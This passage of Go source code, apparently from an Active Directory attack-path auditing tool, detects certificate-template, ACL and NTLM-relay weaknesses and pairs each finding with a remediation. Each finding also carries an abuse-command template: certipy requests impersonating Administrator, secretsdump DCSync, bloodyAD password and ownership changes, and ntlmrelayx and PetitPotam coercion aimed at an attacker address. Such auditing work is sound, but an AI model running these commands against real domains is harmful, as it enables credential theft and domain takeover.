	groupsOf := adcs.GroupClosure(data)
	// lowPrivEnrollers: non-Tier-0 principals holding an enrollment right on the template.
	lowPrivEnrollers := func(tmpl model.CertTemplate) (map[string]string, map[string]model.ACE) {
		names := map[string]string{}
		aces := map[string]model.ACE{}
		for _, ace := range tmpl.ACEs {
			sid := ace.PrincipalSID
			if !adcs.EnrollRight(ace) || sid == "" || dcSIDs[sid] || isPrivPrincipalSID(sid, domainSID) {
				continue
			}
			switch sid {
			case "S-1-5-10", "S-1-3-0", "S-1-3-4", "S-1-5-9", "S-1-5-18":
				continue
			}
			names[sid] = ace.PrincipalName
			aces[sid] = ace
		}
		return names, aces
	}
	for _, tmpl := range data.CertTemplates {
		tmplID := "TMPL:" + strings.ToUpper(tmpl.Name)
		addNode(Node{
			ID:      tmplID,
			Kind:    "CertTemplate",
			Name:    tmpl.Name,
			DN:      tmpl.DN,
			Domain:  domainFQDN,
			IsTier0: false,
			Enabled: !data.PublishedTemplatesCollected || len(tmpl.PublishedOnCAs) > 0,
			Props: map[string]any{
				"enrolleeSuppliesSubject": tmpl.EnrolleeSuppliesSubject,
				"requiresManagerApproval": tmpl.RequiresManagerApproval,
				"ekus":                    tmpl.EKUs,
				"minKeySize":              tmpl.MinKeySize,
				"publishedOnCAs":          tmpl.PublishedOnCAs,
			},
		})
		emitACLAttackEdges(tmplID, tmpl.Name, "template", tmpl.ACEs, tmpl.OwnerSID)

		if data.PublishedTemplatesCollected && len(tmpl.PublishedOnCAs) == 0 {
			continue
		}

		targetCAIDs := caIDs
		caNameArg := "<CA>"
		if len(tmpl.PublishedOnCAs) > 0 {
			targetCAIDs = make([]string, 0, len(tmpl.PublishedOnCAs))
			for _, cn := range tmpl.PublishedOnCAs {
				targetCAIDs = append(targetCAIDs, "CA:"+strings.ToUpper(cn))
			}
			caNameArg = "'" + tmpl.PublishedOnCAs[0] + "'"
		}
		keySizeFlag := ""
		if tmpl.MinKeySize > 2048 {
			keySizeFlag = fmt.Sprintf(" -key-size %d", tmpl.MinKeySize)
		}

		// Detect ESC4 - non-privileged principal can modify this published template to allow ESC1
		hasESC4Control := false
		for _, ace := range tmpl.ACEs {
			if !ace.IsAllow || ace.PrincipalSID == "" || dcSIDs[ace.PrincipalSID] || isPrivPrincipalSID(ace.PrincipalSID, domainSID) {
				continue
			}
			kind, _, _ := classifyACE("template", tmpl.Name, ace.PrincipalName, ace)
			switch kind {
			case "GenericAll", "GenericWrite", "WriteDacl", "WriteOwner", "WriteProperty":
				hasESC4Control = true
			}
			if hasESC4Control {
				break
			}
		}
		if hasESC4Control {
			for _, caID := range targetCAIDs {
				addEdge(tmplID, caID, "ESC4", false, false,
					fmt.Sprintf("ESC4: modifiable template %s published on CA can be reconfigured into ESC1", tmpl.Name),
					fmt.Sprintf("certipy template -u user@%s -p pass -template '%s' -save-old && certipy req -u user@%s -p pass -ca %s -template '%s'%s -upn Administrator@%s", domainFQDN, tmpl.Name, domainFQDN, caNameArg, tmpl.Name, keySizeFlag, domainFQDN),
					"Restrict WriteDacl/WriteOwner/WriteProperty/GenericAll on template "+tmpl.Name+" to Tier-0")
			}
		}

		// Detect ESC1 / ESC2 / ESC3 enrollment edges from non-priv enrollees
		if !tmpl.RequiresManagerApproval && tmpl.AuthorizedSignatures == 0 {
			isESC1 := tmpl.EnrolleeSuppliesSubject && hasAuthEKU(tmpl.EKUs)
			isESC2 := len(tmpl.EKUs) == 0 || hasOID(tmpl.EKUs, "2.5.29.37.0")
			isESC3 := hasOID(tmpl.EKUs, "1.3.6.1.4.1.311.20.2.1")
			if isESC1 || isESC2 || isESC3 {
				escKind := "ESC1"
				if !isESC1 && isESC2 {
					escKind = "ESC2"
				} else if !isESC1 && isESC3 {
					escKind = "ESC3"
				}
				// Only principals that can enroll in the template AND at a
				// publishing CA in NTAuth get an edge, and only to those CAs.
				names, aces := lowPrivEnrollers(tmpl)
				allowed, cas := adcs.Enrollment(data, tmpl, true, names, groupsOf)
				escCAIDs := caIDsFor(cas, targetCAIDs)
				for sid := range allowed {
					ace := aces[sid]
					srcID := ensurePrincipalNode(sid, ace.PrincipalName, ace.PrincipalType)
					addEdge(srcID, tmplID, "Enroll", true, ace.IsInherited,
						"Certificate-Enrollment right on template "+tmpl.Name+" and at CA "+strings.Join(cas, ", "), "", "")
				}
				if len(allowed) > 0 {
					for _, caID := range escCAIDs {
						addEdge(tmplID, caID, escKind, false, false,
							fmt.Sprintf("%s: template %s can mint privileged auth cert", escKind, tmpl.Name),
							fmt.Sprintf("certipy req -u user@%s -p pass -ca %s -template '%s'%s -upn Administrator@%s", domainFQDN, caNameArg, tmpl.Name, keySizeFlag, domainFQDN),
							"Disable EnrolleeSuppliesSubject, enable Manager Approval, or restrict Enroll ACL")
					}
				}
			}
		}

		// Detect ESC13 - issuance policy linked to AD group (msDS-OIDToGroupLink)
		if len(tmpl.LinkedGroups) > 0 && !tmpl.RequiresManagerApproval && hasAuthEKU(tmpl.EKUs) {
			names, aces := lowPrivEnrollers(tmpl)
			allowed, _ := adcs.Enrollment(data, tmpl, true, names, groupsOf)
			for sid := range allowed {
				ace := aces[sid]
				srcID := ensurePrincipalNode(sid, ace.PrincipalName, ace.PrincipalType)
				addEdge(srcID, tmplID, "Enroll", true, ace.IsInherited,
					"Certificate-Enrollment right on ESC13 template "+tmpl.Name, "", "")
				for _, grpDN := range tmpl.LinkedGroups {
					grpID := dnToID[strings.ToLower(grpDN)]
					if grpID == "" {
						grpID = "GROUP:" + strings.ToUpper(shortDNName(grpDN))
						addNode(Node{
							ID:      grpID,
							Kind:    "Group",
							Name:    qualifyName(shortDNName(grpDN), domainFQDN),
							DN:      grpDN,
							Domain:  domainFQDN,
							Enabled: true,
						})
					}
					addEdge(tmplID, grpID, "ESC13", false, false,
						fmt.Sprintf("ESC13: %s issuance policy maps to group %s", tmpl.Name, shortDNName(grpDN)),
						fmt.Sprintf("certipy req -u user@%s -p pass -ca %s -template '%s'%s && certipy auth -pfx user.pfx -domain %s", domainFQDN, caNameArg, tmpl.Name, keySizeFlag, domainFQDN),
						"Remove msDS-OIDToGroupLink or restrict template enrollment permissions")
				}
			}
		}
	}

	// Coerce-and-relay NTLM edges (BloodHound CE edge names): any authenticated
	// user can coerce a computer and relay its machine account somewhere that
	// accepts it, ending in control of the target computer.
	if relayPaths, _ := relay.Paths(data); len(relayPaths) > 0 {
		authUsers := ensurePrincipalNode("S-1-5-11", "NT AUTHORITY\\Authenticated Users", "Group")
		for _, p := range relayPaths {
			tgtID := p.TargetSID
			if nodeMap[tgtID] == nil {
				continue
			}
			poc, rem := relayEdgeText(p)
			addEdge(authUsers, tgtID, p.Kind, false, false, p.Explanation, poc, rem)
		}
	}

	for _, n := range nodeMap {
		g.Nodes = append(g.Nodes, *n)
		if n.IsTier0 {
			g.Stats.Tier0Nodes++
		}
	}
	g.Stats.TotalNodes = len(g.Nodes)
	g.Stats.TotalEdges = len(g.Edges)

	// Solve Tier-0 shortest paths & choke points
	Analyze(g)
	return g
}

func classifyACE(targetKind, targetName, srcName string, ace model.ACE) (kind, poc, rem string) {
	otLower := strings.ToLower(ace.ObjectType)
	// 0xF01FF is the AD "full control" mask: how GenericAll appears once the generic bit is mapped.
	if ace.AccessMask&0x10000000 != 0 || ace.AccessMask&0xF01FF == 0xF01FF {
		return "GenericAll",
			fmt.Sprintf("bloodyAD -u '%s' -p <pass> add genericAll '%s' ...", srcName, targetName),
			"Remove non-Tier0 GenericAll ACE from " + targetName
	}
	if targetKind == "ca" && (ace.AccessMask&0x1 != 0 || ace.AccessMask&0x2 != 0) {
		return "ESC7",
			fmt.Sprintf("certipy ca -u '%s' -p <pass> -ca '%s' -add-officer '%s'", srcName, targetName, srcName),
			"Remove ManageCA/ManageCertificates rights for non-Tier0 principals on CA " + targetName
	}
	if ace.AccessMask&0x40000 != 0 {
		return "WriteDacl",
			fmt.Sprintf("bloodyAD add genericAll / DACL write on '%s'", targetName),
			"Remove non-Tier0 WriteDacl ACE from " + targetName
	}
	if ace.AccessMask&0x80000 != 0 {
		return "WriteOwner",
			fmt.Sprintf("bloodyAD set owner '%s' '%s'", targetName, srcName),
			"Restore Tier-0 owner and remove WriteOwner ACE on " + targetName
	}
	if ace.AccessMask&0x40000000 != 0 || (ace.AccessMask&0x20 != 0 && ace.ObjectType == "" && targetKind != "template" && targetKind != "ca") {
		pocStr := fmt.Sprintf("Targeted Kerberoast / Shadow Credentials / RBCD on '%s'", targetName)
		if targetKind == "computer" {
			pocStr = fmt.Sprintf("certipy shadow auto -u '%s' -p <pass> -account '%s' (or RBCD via msDS-AllowedToActOnBehalfOfOtherIdentity)", srcName, targetName)
		}
		return "GenericWrite",
			pocStr,
			"Remove GenericWrite ACE from " + targetName
	}
	if ace.AccessMask&0x100 != 0 {
		if strings.Contains(otLower, "1131f6ad") || strings.Contains(otLower, "1131f6aa") {
			return "DCSync",
				"secretsdump.py '<domain>/<user>:<pass>@<dc>' -just-dc-ntlm",
				"Remove DS-Replication-Get-Changes(-All) ACE on domain root"
		}
		if strings.Contains(otLower, "00299570") {
			return "ForceChangePassword",
				fmt.Sprintf("bloodyAD set password '%s' 'NewPass123!'", targetName),
				"Remove User-Force-Change-Password ACE"
		}
		if (strings.Contains(otLower, "0e10c968") || strings.Contains(otLower, "a05b8cc2")) && targetKind != "ca" {
			return "Enroll", "", ""
		}
		if ace.ObjectType == "" && targetKind != "ca" && targetKind != "template" {
			return "AllExtendedRights",
				fmt.Sprintf("AllExtendedRights on '%s' (ForceChangePassword / ReadLAPSPassword / DCSync on domain)", targetName),
				"Remove unfiltered AllExtendedRights ACE from " + targetName
		}
	}
	if ace.AccessMask&0x20 != 0 {
		switch {
		case strings.Contains(otLower, "bf9679c0"):
			return "AddMember",
				fmt.Sprintf("bloodyAD add groupMember '%s' '%s'", targetName, srcName),
				"Remove WriteProperty(member) ACE from " + targetName
		case strings.Contains(otLower, "5b47d60f"):
			return "AddKeyCredentialLink",
				fmt.Sprintf("certipy shadow auto -u '%s' -p <pass> -account '%s'", srcName, targetName),
				"Remove WriteProperty(msDS-KeyCredentialLink) ACE"
		case strings.Contains(otLower, "00fbf30c"):
			return "WriteAltSecurityIdentities",
				fmt.Sprintf("bloodyAD set object '%s' altSecurityIdentities -v 'X509:<I>...<SR>...' && gettgtpkinit.py -cert-pfx cert.pfx '%s'", targetName, targetName),
				"Remove WriteProperty(altSecurityIdentities) ACE from " + targetName
		case strings.Contains(otLower, "3f78c3e5"):
			return "WriteAccountRestrictions",
				fmt.Sprintf("bloodyAD set object '%s' msDS-AllowedToActOnBehalfOfOtherIdentity ... && getST.py -spn 'cifs/%s' -impersonate Administrator", targetName, targetName),
				"Remove WriteProperty(msDS-AllowedToActOnBehalfOfOtherIdentity) ACE from " + targetName
		case strings.Contains(otLower, "f3a64788"):
			return "WriteSPN",
				fmt.Sprintf("bloodyAD set object '%s' servicePrincipalName -v 'http/fake'", targetName),
				"Remove WriteProperty(servicePrincipalName) ACE"
		case targetKind == "template" && !strings.Contains(otLower, "0e10c968") && !strings.Contains(otLower, "a05b8cc2"):
			return "WriteProperty",
				fmt.Sprintf("certipy template -u '%s' -p <pass> -template '%s' -save-old", srcName, targetName),
				"Remove WriteProperty ACE on certificate template " + targetName
		}
	}
	if targetKind == "group" && ace.AccessMask&0x8 != 0 && (ace.ObjectType == "" || strings.Contains(otLower, "bf9679c0")) {
		return "AddSelf",
			fmt.Sprintf("bloodyAD add groupMember '%s' '%s'", targetName, srcName),
			"Remove Self-Membership (ADS_RIGHT_DS_SELF) ACE from " + targetName
	}
	if targetKind == "ou" && ace.AccessMask&0x1 != 0 && (ace.ObjectType == "" || strings.Contains(otLower, "bf967a86") || strings.Contains(otLower, "bf967aba")) {
		return "CreateChild",
			fmt.Sprintf("bloodyAD add computer 'PWNPC' '<pass>' --ou '%s'", targetName),
			"Remove non-Tier0 CreateChild ACE from OU " + targetName
	}
	return "", "", ""
}

// caIDsFor maps CA names to graph IDs; with no names it keeps the fallback list.
func caIDsFor(names, fallback []string) []string {
	if len(names) == 0 {
		return fallback
	}
	out := make([]string, 0, len(names))
	for _, n := range names {
		out = append(out, "CA:"+strings.ToUpper(n))
	}
	return out
}

func isEnrollACE(ace model.ACE) bool {
	if ace.AccessMask&0x10000000 != 0 {
		return true
	}
	return ace.AccessMask&0x100 != 0 && (strings.Contains(ace.ObjectType, "0e10c968") || strings.Contains(ace.ObjectType, "a05b8cc2"))
}

func hasAuthEKU(ekus []string) bool {
	if len(ekus) == 0 {
		return true
	}
	for _, e := range ekus {
		switch e {
		case "1.3.6.1.5.5.7.3.2", "1.3.6.1.4.1.311.20.2.2", "1.3.6.1.5.2.3.4", "2.5.29.37.0":
			return true
		}
	}
	return false
}

func hasOID(list []string, oid string) bool {
	for _, s := range list {
		if s == oid {
			return true
		}
	}
	return false
}

func isPrivPrincipalSID(sid, domainSID string) bool {
	if sid == "" {
		return false
	}
	if acl.IsPrivilegedSID(sid) {
		return true
	}
	// Account/Server/Backup/Print Operators: BUILTIN groups, so matched by suffix like
	// acl.IsPrivilegedSID's own universal SIDs - BloodHound CE namespaces a BUILTIN SID by domain
	// (e.g. "CORP.EXAMPLE.COM-S-1-5-32-548"), which an exact match would miss entirely.
	for _, rid := range []string{"S-1-5-32-548", "S-1-5-32-549", "S-1-5-32-550", "S-1-5-32-551"} {
		if sid == rid || strings.HasSuffix(sid, "-"+rid) {
			return true
		}
	}
	for _, rid := range []string{"-498", "-526", "-527"} {
		if strings.HasSuffix(sid, rid) {
			return true
		}
	}
	return false
}

func firstLowPrivGroup(domainSID string) string {
	if domainSID != "" {
		return domainSID + "-513"
	}
	return "S-1-5-11"
}

func qualifyName(sam, domainFQDN string) string {
	if sam == "" {
		return ""
	}
	if strings.Contains(sam, "@") || strings.Contains(sam, "\\") {
		return strings.ToUpper(sam)
	}
	return strings.ToUpper(sam + "@" + domainFQDN)
}

func dnFromFQDN(fqdn string) string {
	parts := strings.Split(strings.ToLower(fqdn), ".")
	var dcs []string
	for _, p := range parts {
		if p != "" {
			dcs = append(dcs, "DC="+p)
		}
	}
	return strings.Join(dcs, ",")
}

func shortDNName(dn string) string {
	first := strings.Split(dn, ",")[0]
	if idx := strings.Index(first, "="); idx >= 0 && idx+1 < len(first) {
		return first[idx+1:]
	}
	return dn
}

func parentDNOf(dn string) string {
	idx := strings.Index(dn, ",")
	if idx < 0 || idx+1 >= len(dn) {
		return ""
	}
	return strings.TrimSpace(dn[idx+1:])
}

// relayEdgeText gives the abuse command and the fix for a coerce-and-relay edge.
func relayEdgeText(p relay.Path) (poc, rem string) {
	coerced := "<coerced host>"
	if len(p.Coerced) > 0 {
		coerced = strings.ToLower(p.Coerced[0])
	}
	to := "<relay target>"
	if len(p.RelayTo) > 0 {
		to = strings.ToLower(p.RelayTo[0])
	}
	switch p.Kind {
	case relay.KindSMB:
		return fmt.Sprintf("impacket-ntlmrelayx -t smb://%s -smb2support -socks ; coercer coerce -t %s -l <attacker_ip> -u '<user>' -p '<pass>'", strings.ToLower(p.TargetName), coerced),
			"Require SMB signing on " + p.TargetName + " and remove computer accounts from its local Administrators"
	case relay.KindLDAP, relay.KindLDAPS:
		scheme := "ldap"
		fix := "Enforce LDAP signing (LDAPServerIntegrity=2) on every DC"
		if p.Kind == relay.KindLDAPS {
			scheme = "ldaps"
			fix = "Require LDAPS channel binding (LdapEnforceChannelBinding=2) on every DC"
		}
		return fmt.Sprintf("impacket-ntlmrelayx -t %s://%s --delegate-access ; PetitPotam.py -u '<user>' -p '<pass>' '<attacker_netbios>@80/x' %s", scheme, to, coerced),
			fix + ", and stop the WebClient service on " + p.TargetName + " if it is not needed"
	case relay.KindADCS:
		tmpl := "Machine"
		if p.TargetIsDC {
			tmpl = "DomainController"
		}
		return fmt.Sprintf("impacket-ntlmrelayx -t http://%s/certsrv/certfnsh.asp -smb2support --adcs --template %s ; PetitPotam.py -u '<user>' -p '<pass>' <attacker_ip> %s", to, tmpl, coerced),
			"Disable NTLM on the CA web enrollment endpoints or require HTTPS with Extended Protection (EPA)"
	case relay.KindADCSRPC:
		return fmt.Sprintf("certipy relay -target rpc://%s -ca '%s' ; PetitPotam.py -u '<user>' -p '<pass>' <attacker_ip> %s", to, p.RelayTo[0], coerced),
			"Enable IF_ENFORCEENCRYPTICERTREQUEST on the CA (certutil -setreg CA\\InterfaceFlags +IF_ENFORCEENCRYPTICERTREQUEST)"
	}
	return "", ""
}
